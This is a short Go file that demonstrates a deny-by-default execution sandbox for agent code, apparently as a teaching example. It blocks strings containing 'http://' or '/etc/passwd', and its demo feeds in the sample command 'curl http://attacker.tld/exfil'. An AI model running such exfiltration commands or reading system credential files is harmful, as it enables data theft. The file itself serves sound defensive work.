package security

import (
	"fmt"
	"strings"
)

// SandboxPolicy defines deny-by-default isolation limits for agent code execution.
type SandboxPolicy struct {
	AllowNetwork bool
	AllowHostFS  bool
	MaxTimeoutMs int
}

// RunInSandbox simulates executing untrusted code under strict isolation checks.
func RunInSandbox(code string, policy SandboxPolicy) (string, error) {
	if !policy.AllowNetwork && strings.Contains(code, "http://") {
		return "", fmt.Errorf("blocked ASI05: outbound network denied in sandbox")
	}
	if !policy.AllowHostFS && strings.Contains(code, "/etc/passwd") {
		return "", fmt.Errorf("blocked ASI05: host filesystem access denied")
	}
	return "sandbox_ok(" + code + ")", nil
}

// RunExecutionSandbox demonstrates the Execution Sandbox pattern.
func RunExecutionSandbox() {
	fmt.Println("=== Execution Sandbox Pattern ===")
	p := SandboxPolicy{AllowNetwork: false, AllowHostFS: false, MaxTimeoutMs: 1000}
	out, err := RunInSandbox("sum(1..10)", p)
	fmt.Printf("  safe: out=%s err=%v\n", out, err)
	_, err2 := RunInSandbox("curl http://attacker.tld/exfil", p)
	fmt.Printf("  egress blocked: %v\n\n", err2)
}
